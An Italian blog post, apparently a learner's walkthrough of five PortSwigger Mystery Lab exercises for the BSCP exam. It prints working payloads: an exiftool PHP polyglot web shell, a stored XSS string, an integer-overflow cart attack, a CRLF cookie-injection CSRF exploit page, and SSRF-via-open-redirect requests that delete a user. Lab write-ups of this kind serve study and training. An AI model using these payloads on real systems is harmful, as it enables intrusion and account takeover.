---
layout: post
title: "Il sink sbagliato: cinque roll a freddo dove leggere ha battuto il pannello"
date: 2026-12-03
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, file-upload, dom-xss, business-logic, csrf, ssrf, open-redirect, identification]
excerpt: "Altri cinque roll a freddo sul Mystery Lab vero di PortSwigger, e il filo scomodo è che non una volta il tool mi ha passato la risposta. Il peggiore è il roll in cui Burp segnalava sicuro 'Request manipulation (DOM-based)' su un sink xhr.open — e la XSS vera era una escapeHTML bucata tre righe sotto, visibile solo leggendo il sorgente. Ogni roll si è deciso leggendo qualcosa che il pannello non mostrava: i byte che l'upload validava, il sorgente, l'aritmetica, a quale cookie era legato il token, il redirect che il server seguiva in silenzio."
description: "Cinque roll sul Mystery Lab: il tool non dava mai la risposta — Burp ha pure nominato il sink sbagliato — e la soluzione stava sempre una lettura più sotto."
image:
  path: /assets/img/favicons/android-chrome-512x512.png
  alt: "0xdiary"
lang: it
page_id: the-wrong-sink
permalink: /posts/the-wrong-sink/
---

Ero già loggato, quindi il lab mi ha sbattuto dritto oltre la porta d'ingresso su un file upload, e io ho fatto la cosa più pigra di tutto il manuale offensivo: chiamo un file `exploit.php`, ci incollo dentro un reader PHP di una riga, premo upload. Rifiutato. Va bene — path traversal nel filename, `..%2fexploit.php`, per uscire dalla cartella degli avatar. Nulla. Sbagliato due volte in novanta secondi, e tutte e due per lo stesso identico motivo che non mi ero preso la briga di controllare: stavo litigando col *nome del file* mentre il server leggeva il *contenuto*. Quel divario — tra la cosa che il tool o la UI ti mette davanti e la cosa che avresti trovato se avessi letto davvero quello che c'era — è ognuno di questi cinque roll.

È la quarta sessione a freddo sul [Mystery Lab]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}) vero di PortSwigger: nessun filtro sullo step, nessun indizio sul topic, obiettivo nascosto al caricamento, casuale su tutti gli stage. La [prima sessione]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}) era nominare lo *stage* senza che nessuno me lo dicesse. La [seconda]({% post_url 2026-11-30-lasciar-guidare-lo-strumento %}) era come, una volta che lo Scanner nomina lo stage, la skill scenda alla variante. La [terza]({% post_url 2026-12-01-il-bug-che-nessuno-scanner-nomina %}) ha trovato il bug per cui nessuno scanner ha una firma. Questa ha affilato il filo successivo, e dopo tre post passati a mezzo-accreditare Burp è un filo che sgonfia un po': in tutti e cinque i roll l'etichetta del tool *non è dove ho vinto*, e in un roll mi ha puntato sul bug sbagliato di netto. Ogni soluzione viveva in qualcosa che ho dovuto leggere — non in qualcosa che un pannello stampava.

## Tabellone

| # | Lab | Stage | Interattivo? | Cosa diceva il tool | Dov'era davvero la risposta |
|---|---|---|---|---|---|
| 1 | RCE via polyglot web shell upload | 3 | No | — (miei tentativi, sbagliati entrambi) | Il server validava il *contenuto*, non estensione o nome |
| 2 | Stored DOM XSS via `escapeHTML` bucata | 1 | No | Scanner: "Request manipulation (DOM-based)" su `xhr.open` | Una `.replace` che scatta una volta sola, tre righe sotto nel sorgente |
| 3 | Low-level logic flaw (integer overflow 32 bit) | logic | No | — (nessun tool nomina l'aritmetica) | Prezzo in centesimi + cap a 2 cifre + totale a 32 bit |
| 4 | CSRF con token legato a cookie non di sessione | 2 | Sì | — (una diagnosi, non una scan) | A quale cookie è legato il token, più una search chiacchierona |
| 5 | SSRF con bypass del filtro via open redirect | 3 | No | — (manuale) | Un redirect che il client server-side segue in silenzio |

Due di questi cinque — i Roll 4 e 5 — sono catene: due bug innocui che mordono solo quando li connetti. Tienilo a mente; è il secondo filo, ed è la forma vera dell'esame.

## La sessione

### Roll 1 — Litigare col filename mentre il server legge il file (RCE via polyglot upload)

La versione onesta è qui sopra: `exploit.php` rifiutato, `..%2fexploit.php` rifiutato, e io seccato con un nome di file per novanta secondi. Il reframe che ha sbloccato è tutto il roll: **l'upload non controllava il nome, controllava i byte.** Il server valida che il file sia un'immagine genuina — la fa il parsing. Un bypass dell'estensione o un trucco di traversal non fanno niente contro questo, perché la cosa ispezionata non è l'etichetta, è il contenuto.

Quindi gli dai un'immagine vera che *per caso* è anche PHP. Un JPEG porta un campo EXIF `Comment`; ci metti il PHP, lasci intatta la struttura JPEG, lo salvi con estensione `.php` così il server lo esegue quando lo richiedi. ExifTool costruisce il polyglot in una riga:

```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" INPUT.jpg -o polyglot.php
```

Lo carichi come avatar, poi lo richiedi e scorri oltre il rumore binario fino ai marker:

```http
GET /files/avatars/polyglot.php
```

La risposta è un'immagine valida piena di byte JPEG, e sepolto in mezzo: `START <secret> END`. Lo leggo, lo submitto, fatto. **Stage 3, non-interattivo** — è remote code execution usata per leggere un file, e nessuno deve cliccare niente.

La lezione d'esame è la disciplina di identificazione che ho saltato: **prima di scegliere un bypass, leggi cosa rifiuta l'upload.** Un filtro su estensione/`Content-Type` e un filtro di validazione del contenuto sono identici da fuori — entrambi dicono solo "no" — ma vogliono attacchi completamente diversi. Il tell costa poco: carica un `.php` liscio (rifiutato in entrambi i casi), poi un `.jpg` vero rinominato `.php` (passa un controllo sul contenuto, fallisce un controllo stretto sull'estensione). Quel singolo confronto ti dice se stai combattendo il nome o i byte, e mi sarei risparmiato novanta secondi facendolo per primo invece di tirare a indovinare due volte.

### Roll 2 — Lo Scanner ha nominato il sink sbagliato (stored DOM XSS)

È il roll che dà il titolo al post. Ho lanciato una scan, e Burp è tornato sicuro:

> **Request manipulation (DOM-based)** — *Data is read from `location.search` and passed to `xhr.open`.*

Un finding vero, con un trace di dynamic analysis pulito: il mio canary fluiva dall'URL dentro `xhr.open`. Così ho passato qualche minuto a provare a weaponizzare `xhr.open` — e non porta da nessuna parte, perché quel sink qui è innocuo. Poi ho fatto la cosa che lo Scanner non può fare per te: ho aperto il JavaScript e l'ho letto.

```javascript
xhr.open("GET", postCommentPath + window.location.search);   // ← quello che il Scanner ha segnalato
xhr.send();

function escapeHTML(html) {
  return html.replace('<', '&lt;').replace('>', '&gt;');       // ← il bug vero
}
```

`String.prototype.replace` con una stringa come primo argomento **sostituisce solo la prima occorrenza.** Quindi `escapeHTML` escapa il primo `<` e il primo `>` e lascia passare tutti i successivi, e `displayComments` butta il risultato in `innerHTML`. Lo Scanner ha segnalato `xhr.open` perché è il flusso di dati che sa *dimostrare* — source-to-sink, meccanicamente. Non può ragionare che una funzione di escape fatta a mano è sottilmente bucata, quindi è rimasto muto sull'unica riga che conta davvero.

Il payload si scrive da solo una volta letto questo: brucia l'unica sostituzione su un `<>` di sacrificio, poi lascia passare pulito il tag vero.

```
<><img src=1 onerror=alert(1)>
```

Postato come commento, salvato, renderizzato, l'`alert` scatta. **Stage 1, non-interattivo per la soluzione** — è un commento stored che esegue al render. La lezione d'esame è netta ed è quella che continuo a ri-imparare: **lo Scanner nomina il sink che sa dimostrare, non il sink che fa vincere.** Un finding DOM è un puntatore a un file da leggere, non un verdetto. Apri il JavaScript, trova il sink vicino a cui il tool ti ha puntato, e poi leggi il *sanitizer davanti ad esso* — lì vive la variante vera, e nessun trace dinamico te la mostrerà.

### Roll 3 — Il bug è aritmetica (low-level logic flaw)

Un e-commerce con carrello, e un articolo che non mi potevo permettere — il classico setup di business logic dove la vulnerabilità non è affatto un sink, è un numero. Nessun tool nomina questo, perché non c'è un payload da riflettere; c'è solo un totale che puoi spingere dove non dovrebbe andare. Tutta l'identificazione è leggere tre vincoli dall'app:

- la giacca costa **133700** — centesimi, non dollari;
- `POST /cart` accetta al massimo una `quantity` a **2 cifre** per richiesta;
- il totale del carrello è un **intero con segno a 32 bit**, quindi wrappa oltre **2147483647**.

Mettili insieme e l'attacco è un'addizione. Aggiungi 99 giacche per richiesta, abbastanza volte, finché il totale va in overflow e atterra su un numero negativo. I Null payloads di Intruder fanno la ripetizione — 323 richieste, concorrenza bloccata a 1 così si sommano in ordine:

```http
POST /cart HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=...
Content-Type: application/x-www-form-urlencoded

productId=1&redir=PRODUCT&quantity=99
```

Poi una singola richiesta in Repeater con `quantity=47` porta il totale a **-$1221.96**, e ricarico il carrello con la quantità giusta di un articolo più economico per trascinarlo nella finestra $0–$100 che il checkout accetta. **Place order.** **Business logic, non-interattivo** — e vale la pena segnalare che non si incastra pulito nella triade foothold/privesc/exfil in cui di solito si inquadra l'esame; un logic flaw è una categoria a sé, e l'esame li include. Il tell di identificazione: quando un negozio ti lascia influenzare un totale e ti mette un cap sospettosamente basso sull'input per richiesta, pensa a *overflow e arrotondamenti*, non a injection. La rabbit hole è la concorrenza — spara quelle 323 richieste in parallelo e si interlacciano invece di sommarsi pulito, e il totale non raggiunge mai il wrap. Blocca il resource pool a uno.

### Roll 4 — Due findings, una strada (CSRF con token legato a cookie non di sessione)

È il roll in cui la skill era *connettere* due cose, non trovarne una. Nessuna delle due metà è un attacco da sola; insieme sono account takeover.

**Finding A — il token è legato alla cookie sbagliata.** La diagnosi è una coppia di scambi di cookie sulla richiesta `change-email`:

- cambio `session=` → vengo **sloggiato**. Quindi `session` identifica l'utente.
- cambio `csrfKey=` → la richiesta è solo **rifiutata**, nessun logout. Quindi `csrfKey` è una cookie *separata*, non parte della sessione.
- scambio la coppia `csrfKey` + `csrf` insieme, presa da un altro account → **accettata**.

Quest'ultimo risultato è la vulnerabilità. Il server controlla solo che il campo `csrf` del form combaci con la cookie `csrfKey` — una coppia auto-consistente — e non verifica mai che `csrfKey` appartenga alla sessione della vittima. Quindi posso coniare una coppia valida `(csrfKey, csrf)` dal *mio* account, e validerà nel browser di chiunque. L'unico ostacolo: il browser della vittima deve davvero mandare la *mia* `csrfKey`.

**Finding B — la search pianta cookie.** La search riflette il termine dentro un header `Set-Cookie` della risposta senza togliere i CRLF. Quindi una richiesta tipo `/?search=test%0d%0aSet-Cookie: csrfKey=MY-KEY` fa emettere al server un vero header `Set-Cookie`, e il browser la salva. È così che piazzo la mia `csrfKey` nella vittima.

**La catena.** La pagina exploit, ospitata sull'exploit server, fa entrambe le cose in ordine:

```html
<form method="POST" action="https://LAB-ID.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="pwned@web-security-academy.net">
    <input type="hidden" name="csrf" value="MY-MATCHING-CSRF-TOKEN">
</form>
<img src="https://LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=MY-KEY%3b%20SameSite=None"
     onerror="document.forms[0].submit()">
```

Segui l'ordine, perché l'ordine *è* l'exploit del bug: l'`<img>` parte per primo, la sua risposta pianta la mia `csrfKey` (con `SameSite=None` così viaggia sul POST cross-site), l'immagine "fallisce" a caricarsi, e solo allora `onerror` submitta il form. Il browser della vittima ora manda la sua `session` + la mia `csrfKey` piantata + il mio `csrf` abbinato; la coppia valida; il cambio email si applica alla vittima. **Stage 2, interattivo.** La trappola — ed è tutta la ragione dell'`<img onerror>` invece di un classico `<script>…submit()</script>` — è il sequenziamento: l'auto-submit parte *prima* che la cookie sia piantata, il form va fuori con la `csrfKey` sbagliata, e fallisce in silenzio. `onerror` è il segnale "cookie settata, ora spara". Prima pianta, poi submit.

### Roll 5 — Il redirect che il server segue per te (SSRF via open redirect)

Uno stock checker con un parametro `stockApi` — la forma della SSRF — ma blindato: rifiuta di puntare a qualsiasi host che non sia l'app stessa. Quindi la SSRF diretta è morta, e la domanda diventa se qualcosa *dentro l'origine permessa* mi inoltra da qualche parte di meglio. Lo fa: `/product/nextProduct?path=...` mette `path` dritto nell'header `Location` di un redirect. Un open redirect — normalmente un'alzata di spalle a bassa severità — e il client server-side dello stock **segue i redirect.**

Questa è la catena, e di nuovo sono due bug innocui: una SSRF filtrata che si fida solo dell'app locale, e un open redirect *sull'*app locale. Punto `stockApi` al redirect dell'app stessa, e lascio che il redirect porti la richiesta all'interfaccia admin interna che il filtro non mi avrebbe mai fatto raggiungere direttamente:

```
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin
```

Il filtro valida l'host *iniziale* (l'app — permesso), il server lo fetcha, prende un `302`, lo segue fino a `192.168.0.12:8080`, e mi restituisce la pagina admin interna. Da lì lo stesso primitivo porta il colpo finale:

```
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

`carlos` cancellato. **Stage 3, non-interattivo.** Il tell di identificazione da portare in esame: quando un parametro SSRF è ristretto a un host in whitelist, smetti di attaccare la SSRF e vai a caccia di un **open redirect sull'host in whitelist** — il filtro controlla dove punti, non dove finisci. La rabbit hole è trattare l'open redirect come un finding a sé e segnalarlo come bassa severità; da solo è rumore, ma come delivery di una SSRF filtrata è l'intero exploit.

## Il pattern

Tre post dentro, stavo raccontando in sordina una storia in cui Burp porta più carico a ogni run — lo stage, poi la variante, poi almeno un hit Collaborator. Questa sessione è la correzione. **In tutti e cinque i roll l'etichetta del tool non era la risposta, e nel Roll 2 era attivamente quella sbagliata.** Lo Scanner ha nominato `xhr.open` mentre il bug exploitabile era una `escapeHTML` bucata che il tool strutturalmente non può vedere. L'upload mi ha dato un "no" piatto che non mi diceva niente sul *perché* finché non ho letto i byte. L'overflow, il legame della cookie, il redirect seguito — nessuno di questi è qualcosa che un pannello stampa; sono cose che trovi leggendo il contenuto, il sorgente, l'aritmetica, la diagnosi. Le ripetizioni mi hanno insegnato a prendere Burp in fretta. Questo run mi ha insegnato che l'output di Burp è un puntatore, e la vittoria è sempre una lettura più in profondità del puntatore.

Il secondo filo è il chaining, ed è quello che conta di più per l'esame. **I Roll 4 e 5 erano ciascuno due bug che da soli non valgono niente.** Un token CSRF legato alla cookie sbagliata è inexploitabile finché una search che inietta CRLF non ti fa piantare quella cookie; una SSRF filtrata è un vicolo cieco finché un open redirect sull'host permesso non ti ci porta attraverso. In entrambi ho trovato in fretta tutte e due le metà e ho comunque dovuto fare il lavoro vero: *vedere che erano un'unica strada.* È esattamente il muscolo che allena l'esame BSCP — l'obiettivo d'esame è una catena attraverso gli stage, e la varietà non è nei singoli bug, è in quali due si connettono.

Il terzo filo è più silenzioso ed è sull'onestà con me stesso: **la prima mossa era sbagliata nei Roll 1, 2 e 5, e sempre per lo stesso motivo** — ho accettato la superficie che la situazione mi passava invece di leggere un layer sotto. Il filename invece dei byte. Il sink segnalato invece del sanitizer. La SSRF bloccata invece del redirect accanto. Tre travestimenti diversi dello stesso errore, e la correzione era identica ogni volta.

## Esame e campo

**Leggi cosa controlla il filtro prima di scegliere un bypass.** Su un upload, un rifiuto di `.php` e un rifiuto di immagine-non-valida sono identici e vogliono attacchi opposti; il test one-shot è un'immagine vera rinominata `.php` contro un file di testo rinominato `.php`. Su una SSRF, una whitelist controlla l'host a cui *punti*, non l'host su cui *atterri* — quindi la mossa è un open redirect sull'host permesso, non un payload SSRF più furbo.

**Un finding DOM è un file da aprire, non un verdetto.** Le issue "Request manipulation (DOM-based)" / DOM-XSS di Burp nominano il sink in cui sanno dimostrare un flusso. Il bug exploitabile è spesso il sanitizer seduto davanti a quel sink — una `escapeHTML` fatta a mano, una `replace` a passata singola, una blacklist con un buco. Leggi il JavaScript a cui punta la issue; la variante è nel codice, non nel titolo della issue.

**Alcuni bug sono aritmetica, e nessuno scanner li nomina.** Un totale che puoi influenzare più un cap sospettosamente basso per richiesta è un tell di overflow/arrotondamento. Null payloads per ripetere, concorrenza bloccata a 1 così le somme atterrano in ordine.

**Cataloga le catene, non i bug.** Due roll su cinque erano due findings ciascuno, innocui separati, letali insieme — CSRF-cookie-sbagliata + CRLF cookie injection, SSRF-filtrata + open redirect. L'esame è costruito esattamente con questi giunti. Quando un finding sembra inexploitabile da solo, la domanda non è "è reale?" — è "quale *secondo* bug lo trasformerebbe in una strada?"

**Interattivo o no.** Quattro di questi cinque erano non-interattivi — l'upload RCE, la stored XSS al render, l'overflow, la SSRF — il profilo che vuoi sotto l'orologio. L'unico che serviva una vittima (Roll 4) aveva una trappola di sequenziamento, e la disciplina è la stessa di ogni trappola di delivery: rendi l'ordine dimostrabilmente giusto in locale (`onerror` dopo la cookie, non un auto-submit alla cieca) prima di spedirlo alla vittima.

## Cosa viene dopo

Il "cosa viene dopo" del run scorso era rendere automatico lo sweep a mano delle superfici invisibili. Questo run punta a un riflesso diverso: **leggi la cosa accanto a cui il tool è fermo.** Quando Burp segnala un sink, voglio che aprire il sorgente sia automatico quanto leggere il titolo della issue — perché il Roll 2 mi è costato minuti che avrei risparmiato diffidando dell'etichetta a colpo d'occhio. E voglio che la domanda del chaining — *quale secondo bug trasforma questo vicolo cieco in una strada?* — scatti nell'istante in cui un finding sembra inexploitabile, invece che dopo averlo scartato. Le prossime sessioni cacciano apposta i lab dove il bug di testa è un depistaggio e l'exploit è un giunto: SSRF alimentata da open redirect, CSRF alimentata da cookie injection, tutta la famiglia dove la vittoria è vedere due findings come un'unica strada. Quando quella domanda è un riflesso e non un ripensamento, prenoto l'esame.

## Takeaway

- Prima di scegliere un bypass dell'upload, leggi cosa rifiuta il server: un filtro sull'estensione e uno sulla validazione del contenuto sono identici ma vogliono attacchi opposti — e un controllo sul contenuto cade con un polyglot (immagine vera + PHP nell'EXIF, salvato `.php`), non con un file rinominato o un trucco di traversal.
- Lo Scanner nomina il sink in cui sa dimostrare un flusso, non il sink che fa vincere — un finding DOM-XSS è un puntatore per aprire il JavaScript e leggere il *sanitizer* (una `replace` one-shot, una `escapeHTML` fatta a mano), che nessun trace dinamico mostrerà.
- Alcuni bug sono aritmetica: un totale che puoi influenzare più un cap basso per richiesta è un tell di overflow a 32 bit — Null payloads per ripetere, concorrenza bloccata a 1 così le somme atterrano in ordine.
- Le catene sono la forma vera dell'esame: un token CSRF legato a una cookie non di sessione è morto finché una search che inietta CRLF non pianta quella cookie; una SSRF filtrata è morta finché un open redirect sull'host permesso non ti ci porta attraverso — trova il secondo bug che trasforma un vicolo cieco in una strada.
- Quando la delivery dipende dall'ordine (pianta una cookie, poi submitta), usa `<img onerror>` come segnale "ora vai" — un auto-submit alla cieca parte prima che la cookie atterri e fallisce in silenzio.

## Riferimenti utili

- [PortSwigger Web Security Academy: File upload vulnerabilities](https://portswigger.net/web-security/file-upload) · [DOM-based vulnerabilities](https://portswigger.net/web-security/dom-based) · [Business logic vulnerabilities](https://portswigger.net/web-security/logic-flaws) · [CSRF](https://portswigger.net/web-security/csrf) · [SSRF](https://portswigger.net/web-security/ssrf)
- [PortSwigger: RCE via polyglot web shell upload](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload) · [Low-level logic flaw](https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-low-level) · [CSRF where token is tied to non-session cookie](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie) · [SSRF with filter bypass via open redirection](https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection-vulnerability)
- [La terza sessione a freddo — il bug che nessuno scanner nomina]({% post_url 2026-12-01-il-bug-che-nessuno-scanner-nomina %}) · [La seconda — lasciar guidare lo strumento]({% post_url 2026-11-30-lasciar-guidare-lo-strumento %}) · [La prima sessione sul Mystery Lab vero]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %})
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [I miei appunti d'esame BSCP](https://github.com/matteo-brandolino/bscp-exam-notes)

*Tutte le tecniche mostrate sono state eseguite in un ambiente di laboratorio isolato (Web Security Academy di PortSwigger). Attaccare sistemi che non possiedi o per cui non hai un'autorizzazione scritta è illegale nella maggior parte delle giurisdizioni.*
